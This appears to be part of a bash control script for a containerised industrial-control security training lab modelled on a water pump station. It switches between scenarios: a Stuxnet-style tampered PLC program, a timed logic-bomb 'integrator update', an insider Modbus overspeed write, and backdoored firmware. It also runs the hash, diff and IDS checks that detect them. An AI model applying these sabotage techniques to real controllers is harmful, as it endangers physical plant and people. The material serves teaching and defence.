        unsquashfs -d /work/a \"\$A\" >/dev/null 2>&1 || { echo '(images are not squashfs; falling back to binwalk/strings diff)'; diff <(binwalk \"\$A\") <(binwalk \"\$B\"); exit 0; }
        unsquashfs -d /work/b \"\$B\" >/dev/null 2>&1
        echo; echo '--- files added / removed ---'
        diff <(cd /work/a && find . -type f -o -type l | sort) <(cd /work/b && find . -type f -o -type l | sort) | grep -E '^[<>]' | sed 's/^</  removed:/; s/^>/  added:  /'
        echo; echo '--- files changed (content) ---'
        (cd /work/a && find . -type f | sort) | while read f; do
          if [ -f \"/work/b/\$f\" ] && ! cmp -s \"/work/a/\$f\" \"/work/b/\$f\"; then echo \"  changed: \${f#.}\"; fi
        done
        echo; echo '--- what changed, line by line ---'
        diff -ru /work/a /work/b | grep -E '^[-+][^-+]' | sed 's/^/  /' | head -40" ;;
    "") echo "firmware list | unpack <image> | compare <a> <b>"; echo "  images: clean, update (or a path to your own .squashfs/.bin)";;
    *) c_red "firmware list | unpack <image> | compare <a> <b>"; return 1;;
  esac
}

# ---- PLC 1 program integrity (OT 6) ---------------------
# The approved program lives on the engineering workstation (EWS) project in
# this repo; v4 is the "integrator update" for OT 6. Programs are copied into
# PLC1 with docker cp and compiled there, so they work with any plc image.
ROOT="$(cd "$HERE/.." && pwd)"
EWS_PROJ="$HERE/images/ews/projects/aquavia_pumpstation"
APPROVED_ST="$EWS_PROJ/programs/pump_station_v3.st"
UPDATE_ST="$EWS_PROJ/incoming/pump_station_v4.st"
EXPORTS="$ROOT/exports"

_sha(){ if command -v sha256sum >/dev/null 2>&1; then sha256sum "$1" | cut -d' ' -f1; else shasum -a 256 "$1" | cut -d' ' -f1; fi; }

# load an ST file from the host onto PLC1, register it in OpenPLC's program
# list (so the web dashboard names it), compile, restart in RUN mode.
_plc_load_file(){ # host-file plc-filename "name" "description"
  local src="$1" st="$2" name="$3" descr="$4"
  [ -f "$src" ] || { c_red "no such file: $src"; return 1; }
  case "$st" in *[!A-Za-z0-9_.-]*|"") c_red "bad PLC file name: $st"; return 1;; esac
  c_dim "loading PLC1 program: $st  ($(basename "$src"))"
  docker cp "$src" "aquavia-plc1:/docker_persistent/st_files/$st" >/dev/null || { c_red "copy to PLC1 failed (is the lab up?)"; return 1; }
  local nm="${name//\'/}" ds="${descr//\'/}"
  if ! docker exec aquavia-plc1 bash -c "
      cd /workdir/webserver
      prev=\$(cat /docker_persistent/active_program)
      if ./scripts/compile_program.sh '$st' >/tmp/compile.log 2>&1 && ! grep -q 'finished with errors' /tmp/compile.log; then
        sqlite3 /docker_persistent/openplc.db \"DELETE FROM Programs WHERE File='$st'; INSERT INTO Programs (Name, Description, File, Date_upload) VALUES ('$nm', '$ds', '$st', strftime('%s','now')); UPDATE Settings SET Value='true' WHERE Key='Start_run_mode';\"
        echo '$st' > /docker_persistent/active_program
      else
        echo \"\$prev\" > /docker_persistent/active_program
        exit 1
      fi"; then
    c_red "compile FAILED - PLC1 keeps running the previous program. Compiler output:"
    docker exec aquavia-plc1 sh -c "grep -iE 'error|warning' /tmp/compile.log | head -20"
    return 1
  fi
  $COMPOSE restart plc1 >/dev/null
  c_dim "waiting for PLC1 runtime..."
  for _ in $(seq 1 25); do [ "$(_plc_local ir 10)" != ERR ] && { c_green "PLC1 running $st"; return 0; }; sleep 1; done
  c_red "PLC1 did not come back on Modbus"; return 1
}

# which file is PLC1 running? (OpenPLC's active_program + its program list)
_plc_running(){ docker exec aquavia-plc1 cat /docker_persistent/active_program 2>/dev/null | tr -d '\r\n'; }

# copy the running program's source out of PLC1 -> exports/
_plc_export(){ # [out-file]
  local st out; st=$(_plc_running)
  [ -n "$st" ] || { c_red "cannot read PLC1 (is the lab up?)"; return 1; }
  mkdir -p "$EXPORTS"
  out="${1:-$EXPORTS/plc1-running-$(date +%Y%m%d-%H%M%S).st}"
  case "$out" in /*) ;; *) out="$CALLER_PWD/$out";; esac
  docker cp "aquavia-plc1:/docker_persistent/st_files/$st" "$out" >/dev/null || { c_red "export failed"; return 1; }
  echo "$out"
}

cmd_program(){
  local sub="${1:-}"; shift || true
  case "$sub" in
    export)
      local st out name; st=$(_plc_running)
      out=$(_plc_export "${1:-}") || return 1
      name=$(docker exec aquavia-plc1 sqlite3 /docker_persistent/openplc.db "SELECT Name FROM Programs WHERE File='$st' LIMIT 1" 2>/dev/null)
      echo "PLC1 runs:  $st  (\"$name\")"
      echo "exported:   ${out#$ROOT/}"
      echo "sha256:     $(_sha "$out")"
      ;;
    hash)
      local tmp rh ah st; st=$(_plc_running); tmp=$(mktemp); _plc_export "$tmp" >/dev/null || { rm -f "$tmp"; return 1; }
      rh=$(_sha "$tmp"); ah=$(_sha "$APPROVED_ST"); rm -f "$tmp"
      printf "%-9s %s  %s\n" running "$rh" "PLC1:$st"
      printf "%-9s %s  %s\n" approved "$ah" "${APPROVED_ST#$ROOT/}"
      if [ "$rh" = "$ah" ]; then c_green "MATCH - PLC1 runs the approved program"; else c_red "MISMATCH - PLC1 does NOT run the approved program (./lab program diff)"; return 2; fi
      ;;
    diff)
      local tmp st rc=0; st=$(_plc_running); tmp=$(mktemp); _plc_export "$tmp" >/dev/null || { rm -f "$tmp"; return 1; }
      diff -u --label "approved: ${APPROVED_ST#$ROOT/}" --label "running: PLC1:$st" "$APPROVED_ST" "$tmp" || rc=$?
      rm -f "$tmp"
      [ $rc -eq 0 ] && c_green "no differences: PLC1 runs the approved program"
      [ $rc -le 1 ] || return $rc
      return 0
      ;;
    load)
      local f="${1:-}" st
      [ -n "$f" ] || { echo "program load <file.st> [name]   compile + run an ST file on PLC1"; return 1; }
      case "$f" in /*) ;; *) f="$CALLER_PWD/$f";; esac
      st="$(basename "$f")"; st="${st// /_}"
      _plc_load_file "$f" "$st" "${2:-$st}" "loaded with ./lab program load"
      ;;
    approved|restore)
      _plc_load_file "$APPROVED_ST" pump_station_v3.st "Aquavia Pump Station v3.0" "approved 2025-03-14 (MOC-2025-007)"
      ;;
    *)
      echo "program export [file]   copy PLC1's running program to exports/ (+ sha256)"
      echo "program hash            sha256 running vs approved (pump_station_v3.st): MATCH / MISMATCH"
      echo "program diff            unified diff approved -> running"
      echo "program load <file.st>  compile + run any ST file on PLC1"
      echo "program approved        load the approved v3 again"
      [ -z "$sub" ] || return 1
      ;;
  esac
}

# OT 6 integrator update: v4 with its bomb delay set for class (default 3m)
_load_update(){ # [delay e.g. 3m, 90s, 1m30s]
  local d="${1:-3m}" tmp
  [[ "$d" =~ ^([0-9]+m)?([0-9]+s)?$ && -n "$d" ]] || { c_red "delay must look like 3m, 90s or 1m30s (got: $d)"; return 1; }
  tmp="$(mktemp -d)/pump_station_v4.st"
  sed -E "s/(bearing_test_delay : TIME := )T#[0-9ms]+;/\1T#$d;/" "$UPDATE_ST" > "$tmp"
  grep -q "bearing_test_delay : TIME := T#$d;" "$tmp" || { c_red "could not set the delay in $UPDATE_ST"; return 1; }
  _plc_load_file "$tmp" pump_station_v4.st "Aquavia Pump Station v4.0" "Nordwasser service update NW-4471" || return 1
  rm -rf "$(dirname "$tmp")"
}

# ---- device firmware versions (OT 2 patch demo) ----------
# compose reads $HERE/.env, so a patched version persists until cleared.
_env_set(){ local k="$1" v="$2" f="$HERE/.env"; touch "$f"; grep -v "^${k}=" "$f" 2>/dev/null > "$f.tmp" || true; mv "$f.tmp" "$f"; echo "${k}=${v}" >> "$f"; }
_env_del(){ local f="$HERE/.env"; [ -f "$f" ] || return 0; grep -v "^${1}=" "$f" > "$f.tmp" || true; mv "$f.tmp" "$f"; }
_env_clear_versions(){ local f="$HERE/.env"; [ -f "$f" ] && { sed -i.bak '/^METER_FW=/d;/^PLC2_FW=/d;/^S7_FW=/d;/^CAM_FW=/d' "$f"; rm -f "$f.bak"; }; }

# patch a field device in a maintenance window: set its NEW firmware and
# recreate it, so 07_inventory shows the version change. OLD -> NEW:
#   meter METER_FW 2.1->2.3   plc2 PLC2_FW 1.4.2->1.5.0
#   s7 S7_FW V4.2.3->V4.6.1   camera CAM_FW 10.12.114->11.11.73
cmd_patch(){
  local dev="${1:-}" svc key new
  [ -z "$dev" ] && { echo "patch <meter|plc2|s7|camera|all>   apply the new firmware (maintenance window)"; return; }
  if [ "$dev" = all ]; then for d in meter plc2 s7 camera; do cmd_patch "$d"; done; return; fi
  case "$dev" in
    meter)  svc=meter;  key=METER_FW; new="2.3";;
    plc2)   svc=plc2;   key=PLC2_FW;  new="1.5.0";;
    s7)     svc=s7;     key=S7_FW;    new="V 4.6.1";;
    camera) svc=camera; key=CAM_FW;   new="11.11.73";;
    *) c_red "unknown device: $dev (meter|plc2|s7|camera|all)"; return 1;;
  esac
  c_dim "maintenance window: taking $dev down, installing $new ..."
  _env_set "$key" "$new"
  $COMPOSE up -d --force-recreate "$svc" >/dev/null 2>&1
  sleep 4
  c_green "patched $dev -> $key=$new (device recreated; re-run ./lab attack 07_inventory.py to see it)"
}

# capture traffic to a pcap in ./captures/ (Wireshark on the Kali VM).
# Runs tcpdump inside a participant's network namespace, so it sees the
# unicast Modbus that a plain sniffer on a switched bridge would miss.
cmd_capture(){
  local net="${1:-}" secs="${2:-20}" target="${3:-}"
  [ -z "$net" ] && { echo "capture <field|control|dmz|it> [seconds] [container]   write a pcap to ./captures/"; return; }
  if [ -z "$target" ]; then
    case "$net" in
      field)   target=aquavia-plc1;;       # all Modbus to/from PLC 1
      control) target=aquavia-hmi;;
      dmz)     target=aquavia-historian;;
      it)      target=aquavia-attacker;;
      *) c_red "unknown net: $net (field|control|dmz|it)"; return 1;;
    esac
  fi
  mkdir -p "$HERE/../captures"
  local out="${net}-$(date +%Y%m%d-%H%M%S).pcap"
  c_dim "capturing ${secs}s on ${target} -> captures/$out  (Ctrl+C-safe)"
  docker run --rm --net "container:$target" -v "$HERE/../captures":/caps "$(_img attacker)" \
    tcpdump -i any -w "/caps/$out" -G "$secs" -W 1 2>/dev/null || { c_red "capture failed (is the lab up?)"; return 1; }
  c_green "wrote captures/$out   open in Wireshark; filter: tcp.port==502 (Modbus)"
}

cmd_scenario(){
  local name="${1:-}"
  case "$name" in
    default)             _env_clear_versions; _plc_program aquavia_pump.st; FW_RULESET=permissive $COMPOSE up -d firewall; $COMPOSE up -d --force-recreate meter plc2 s7 camera >/dev/null 2>&1; docker compose -f "$HERE/docker-compose.yml" up -d --force-recreate attacker >/dev/null 2>&1; _ids_off; _zeek_off; ;;
    ot3-hardened|ot8-blue) _plc_program aquavia_pump_hardened.st; FW_RULESET=segmented $COMPOSE up -d firewall; c_green "interlock + segmented firewall active"; _ids_on; ;;
    stuxnet|ot4)         _plc_program aquavia_pump_stuxnet.st; c_green "tampered program: HMI shows normal, motor overheats"; ;;
    ot3-insider)         docker compose -f "$HERE/docker-compose.yml" -f "$HERE/docker-compose.insider.yml" up -d attacker >/dev/null 2>&1; c_green "attacker now ON the field network (10.10.1.100, NIC eth1) for MITM"; c_dim "  run: ./lab attack 05_mitm.py --mode tamper --speed 9999   (auto-detects the field NIC; override with --iface)"; ;;
    ot2-old-firmware)    _env_clear_versions; FW_RULESET=permissive $COMPOSE up -d --force-recreate firewall meter plc2 s7 camera >/dev/null 2>&1; c_green "old-firmware state: meter 2.1, plc2 1.4.2, s7 V4.2.3, camera 10.12.114 (run ./lab patch <dev> to update)"; ;;
    ot2-patched)         cmd_patch all; ;;
    ot7-monitor)         _ids_on; _zeek_on; c_dim "  alerts: ./lab alerts [-f|json]   zeek: ./lab zeek [aquavia|modbus|conn|http|notice]   attacks: ./lab replay   (plant itself unchanged)"; ;;
    ot6-approved)        cmd_program approved && c_green "PLC1 runs the approved program v3.0 (check: ./lab program hash)"; ;;
    ot6-integrator-update) _load_update "${2:-3m}" && { c_green "integrator update v4.0 (NW-4471) loaded. It looks fine now; its 'bearing self-test' starts ${2:-3m} after this load."; c_dim "  catch it: ./lab program hash | ./lab program diff   watch it: ./lab status (motor temp, discharge pressure)"; }; ;;
    "")   echo "scenarios: default ot2-old-firmware ot2-patched ot3-insider ot3-hardened ot6-approved ot6-integrator-update [delay] ot7-monitor ot8-blue stuxnet"; ;;
    *)    c_red "unknown scenario: $name"; exit 1; ;;
  esac
}

cmd_attack(){
  local script="${1:-}"; shift || true
  [ -z "$script" ] && { echo "scripts:"; docker exec aquavia-attacker ls /attacker/scripts; return; }
  # -t only with a real terminal, so scripts/CI can run attacks too
  local tty=-i; [ -t 0 ] && [ -t 1 ] && tty=-it
  docker exec "$tty" aquavia-attacker python3 "/attacker/scripts/$script" "$@"
}

# OT 6 / OT 7 checks (part of ./lab selftest; alone: ./lab selftest ot6-ot7).
# Passive only: no attack traffic. Uses fail/_expect from the caller.
_selftest_ot67(){
  echo "-- OT 6: program integrity + integrator update --"
  cmd_scenario ot6-approved >/dev/null 2>&1
  local ph; ph=$(cmd_program hash 2>&1 | tail -1 || true)
  _expect "ot6-approved: ./lab program hash says MATCH" "echo \"\$ph\" | grep -q MATCH && ! echo \"\$ph\" | grep -q MISMATCH" "$ph"
  sp=$(_plc_local ir 10); _expect "ot6-approved: v3 runs pump 1 at 50%" "[ \"$sp\" = 50 ]" "$sp"
  cmd_scenario ot6-integrator-update 15s >/dev/null 2>&1
  ph=$(cmd_program hash 2>&1 | tail -1 || true)
  _expect "ot6-integrator-update: hash says MISMATCH" "echo \"\$ph\" | grep -q MISMATCH" "$ph"
  local df; df=$( (cmd_program diff 2>/dev/null || true) | grep -c bearing_test || true)
  _expect "ot6-integrator-update: diff shows the bearing_test logic" "[ \"$df\" -ge 3 ]" "$df lines"
  sleep 50   # 15 s delay + warm-up, then the motor heats 2 C/s
  local bsp btemp bdis; bsp=$(_plc_local ir 10); btemp=$(_plc_local ir 11); bdis=$(_plc_local ir 2)
  _expect "v4 bomb: HMI speed (IR10) still shows 50" "[ \"$bsp\" = 50 ]" "$bsp"
  _expect "v4 bomb: motor temp (IR11) > 80 C" "[ \"$btemp\" != ERR ] && [ \"$btemp\" -gt 80 ]" "$btemp"
  _expect "v4 bomb: discharge (IR2) = 4088 mbar (real 130 %)" "[ \"$bdis\" = 4088 ]" "$bdis"
  echo "-- OT 7: sensors (passive checks) --"
  cmd_scenario default >/dev/null 2>&1 || true
  cmd_scenario ot7-monitor >/dev/null 2>&1 || true
  sleep 3
  if docker image inspect "$(_img zeek)" >/dev/null 2>&1; then
    local zk=no; _zeek_running && zk=yes || true
    _expect "Zeek sensor running in ot7-monitor" "[ $zk = yes ]" "$zk"
    sleep 8
    local zl; zl=$(docker exec aquavia-zeek sh -c "grep -c '\"src\":\"10.10.1.5\"' /var/log/zeek/aquavia_modbus.log" 2>/dev/null || echo 0)
    _expect "Zeek logs the HMI's Modbus polls (aquavia_modbus.log)" "[ \"$zl\" -gt 0 ]" "$zl lines"
  else
    c_dim "  SKIP Zeek checks: image $(_img zeek) not available yet"
  fi
  if docker exec aquavia-suricata grep -q 9000151 /etc/otlab/rules/aquavia.rules 2>/dev/null; then
    local up; up=$(docker logs aquavia-suricata 2>&1 | grep -c "PLC web only" || true)
    _expect "Suricata also watches the IT + DMZ legs (port 8080)" "[ \"$up\" -ge 2 ]" "$up"
  else
    c_dim "  SKIP upload-rule checks: suricata image predates sid 9000151"
  fi
  local bl; bl=$(_field_pcap 12 selftest-baseline.pcap >/dev/null 2>&1; _summary /caps/selftest-baseline.pcap 2>/dev/null | grep -c "10.10.1.5    -> 10.10.1.10   FC4" || true)
  _expect "./lab baseline: summary shows the HMI's FC4 polls of PLC1" "[ \"$bl\" -ge 1 ]" "$bl"
  rm -f "$ROOT/captures/selftest-baseline.pcap"

  echo "-- OT 6: firmware unpack + compare --"
  local fwc; fwc=$( (cmd_firmware compare clean update 2>/dev/null || true) | grep -c "telnet_enabled=1\|0.0.0.0/0\|authorized_keys" || true)
  _expect "firmware compare reveals the backdoor (telnet/ACL/ssh key)" "[ \"$fwc\" -ge 2 ]" "$fwc hits"
}

cmd_selftest(){
  local fail=0
  echo "== Aquavia lab selftest =="
  cmd_reset >/dev/null 2>&1 || true
  sleep 6
  _expect(){ # label  actual  cond
    if eval "$2"; then c_green "PASS: $1"; else c_red "FAIL: $1 (got: $3)"; fail=1; fi; }

  local sp; sp=$(_mb_read $PLC1 ir 10)
  _expect "PLC1 auto-started in RUN mode (no Start PLC)" "[ \"$sp\" != ERR ]" "$sp"
  _expect "PLC1 pump1 running at 50%" "[ \"$sp\" = 50 ]" "$sp"
  local lvl; lvl=$(_mb_read $PLC2 ir 0); _expect "PLC2 reservoir reporting" "[ \"$lvl\" != ERR ]" "$lvl"
  curl -fsS -o /dev/null --max-time 6 http://localhost:1881 && _expect "FUXA HMI serving" true || _expect "FUXA HMI serving" false notserving
  curl -fsS -o /dev/null --max-time 5 http://localhost:8086 && _expect "Historian serving" true || _expect "Historian serving" false notserving

  echo "-- recon tools (real nmap from the attacker) --"
  local nm; nm=$(_tmo 60 docker exec aquavia-attacker nmap -n -Pn -p 502 --script modbus-discover $METER 2>/dev/null || true)
  _expect "nmap modbus-discover identifies the meter (FC17/FC43)" "echo \"\$nm\" | grep -q 'Device identification: Janitza'" "$(echo "$nm" | grep -E 'modbus|timed out' | tr '\n' ' ')"
  nm=$(_tmo 60 docker exec aquavia-attacker nmap -n -Pn -p 102 --script s7-info $S7 2>/dev/null || true)
  _expect "nmap s7-info shows firmware 4.2.3" "echo \"\$nm\" | grep -q 'Version: 4.2.3'" "$(echo "$nm" | grep -i version | tr '\n' ' ')"

  echo "-- patch keeps the process state --"
  local l1 l2; l1=$(_mb_read $PLC2 ir 0)
  cmd_patch plc2 >/dev/null; sleep 3
  l2=$(_mb_read $PLC2 ir 0)
  _expect "patch plc2: reservoir level survives the restart (was $l1)" "[ \"\$l1\" != ERR ] && [ \"\$l2\" != ERR ] && [ \$(( l2 - l1 )) -le 30 ] && [ \$(( l1 - l2 )) -le 30 ]" "$l2"

  echo "-- scenario: stuxnet --"; cmd_scenario stuxnet >/dev/null
  sleep 6   # let the motor heat so the 'tell' is visible
  local rsp rtemp; rsp=$(_mb_read $PLC1 ir 10); rtemp=$(_mb_read $PLC1 ir 11)
  _expect "stuxnet: HMI speed still shows 50" "[ \"$rsp\" = 50 ]" "$rsp"
  _expect "stuxnet: motor temp climbs >40 (the tell)" "[ \"$rtemp\" != ERR ] && [ \"$rtemp\" -gt 40 ]" "$rtemp"

  echo "-- scenario: ot3-hardened --"; cmd_scenario ot3-hardened >/dev/null
  # interlock is a PLC property: write 9999 and read back via the PLC itself
  _plc_local hr 10 9999 >/dev/null; sleep 2
  local hsp; hsp=$(_plc_local ir 10)
  _expect "hardened: overspeed clamped (actual speed<=60 despite 9999 write)" "[ \"$hsp\" != ERR ] && [ \"$hsp\" -le 60 ]" "$hsp"
  # segmentation: the attacker on IT can no longer reach the field PLC
  local blocked; blocked=$(_mb_read $PLC1 ir 10)
  _expect "hardened: firewall blocks attacker(IT)->field PLC" "[ \"$blocked\" = ERR ]" "$blocked"

  echo "-- detection: Suricata catches a rogue Modbus write (insider on field) --"
  # ot3-hardened turned the sensor on. The insider sits on the field network and
  # bypasses the firewall, so only monitoring can see this. Harmless: the
  # hardened interlock clamps the 9999 write, and default reloads everything.
  local ids_up=no; _ids_running && ids_up=yes
  _expect "IDS sensor running in ot3-hardened" "[ $ids_up = yes ]" "$ids_up"
  cmd_scenario ot3-insider >/dev/null 2>&1; sleep 3
  cmd_alerts clear >/dev/null 2>&1 || true
  local w1 w2 fl=""
  w1=$(_mb_write $PLC1 hr 10 9999); w2=$(_mb_write $PLC1 co 0 1)   # coil 0 = 1: pump 1 stays on (no-op, still a write)
  for _ in $(seq 1 15); do
    fl=$(docker exec aquavia-suricata cat /var/log/suricata/fast.log 2>/dev/null || true)
    echo "$fl" | grep -q ':9000101:' && echo "$fl" | grep -q ':9000102:' && echo "$fl" | grep -q ':9000111:' && break
    sleep 1
  done
  echo "$fl" | sed 's/^/    /' | cut -c1-170
  _expect "insider writes sent from 10.10.1.100 (FC6 + FC5)" "[ \"$w1\" = OK ] && [ \"$w2\" = OK ]" "$w1/$w2"
  _expect "suricata: rogue FC6 holding-register write alert (sid 9000102)" "echo \"\$fl\" | grep ':9000102:' | grep -q '10.10.1.100'" "no 9000102"
  _expect "suricata: rogue FC5 coil write alert (sid 9000101)" "echo \"\$fl\" | grep ':9000101:' | grep -q '10.10.1.100'" "no 9000101"
  _expect "suricata: overspeed setpoint >100% alert (sid 9000111)" "echo \"\$fl\" | grep -q ':9000111:'" "no 9000111"
  _expect "suricata: HMI's own traffic raises no rogue-write alert" "! echo \"\$fl\" | grep -E ':900010[1-4]:' | grep -q '10.10.1.5:'" "HMI flagged"

  _selftest_ot67
  echo "-- restoring default --"; cmd_scenario default >/dev/null 2>&1 || c_dim "  (restore to default scenario warned; not a test failure)"
  echo
  [ $fail -eq 0 ] && c_green "SELFTEST PASSED" || { c_red "SELFTEST HAD FAILURES"; return 1; }
}

case "${1:-}" in
  start) cmd_start ;;
  stop) cmd_stop ;;
  reset) cmd_reset ;;
  status) cmd_status ;;
  logs) shift; cmd_logs "$@" ;;
  scenario) shift; cmd_scenario "$@" ;;
  program) shift; cmd_program "$@" ;;
  firmware) shift; cmd_firmware "$@" ;;
  patch) shift; cmd_patch "$@" ;;
  capture) shift; cmd_capture "$@" ;;
  attack) shift; cmd_attack "$@" ;;
  alerts) shift; cmd_alerts "$@" ;;
  zeek) shift; cmd_zeek "$@" ;;
  rules) cmd_rules ;;
  replay) shift; cmd_replay "$@" ;;
  baseline) shift; cmd_baseline "$@" ;;
  capture-field) shift; cmd_capture_field "$@" ;;
  selftest) shift; if [ "${1:-}" = ot6-ot7 ]; then
              fail=0; _expect(){ if eval "$2"; then c_green "PASS: $1"; else c_red "FAIL: $1 (got: $3)"; fail=1; fi; }
              _selftest_ot67; cmd_scenario default >/dev/null 2>&1
              [ $fail -eq 0 ] && c_green "OT 6/7 SELFTEST PASSED" || { c_red "OT 6/7 SELFTEST HAD FAILURES"; exit 1; }
            else cmd_selftest; fi ;;
  build) cmd_build ;;
  images) shift; cmd_images "$@" ;;
  update) cmd_update ;;
  *) echo "usage: lab {start|stop|reset|status|build|images [ghcr|local]|update|logs [svc]|scenario <name>|program export|hash|diff|load|approved|firmware unpack|compare|patch <device>|capture <net> [secs]|attack <script> [args]|alerts [N|-f|json|clear]|zeek [log] [N|-f]|rules|replay <attack>|baseline [min]|capture-field [s] [name]|selftest}"; exit 1 ;;
esac
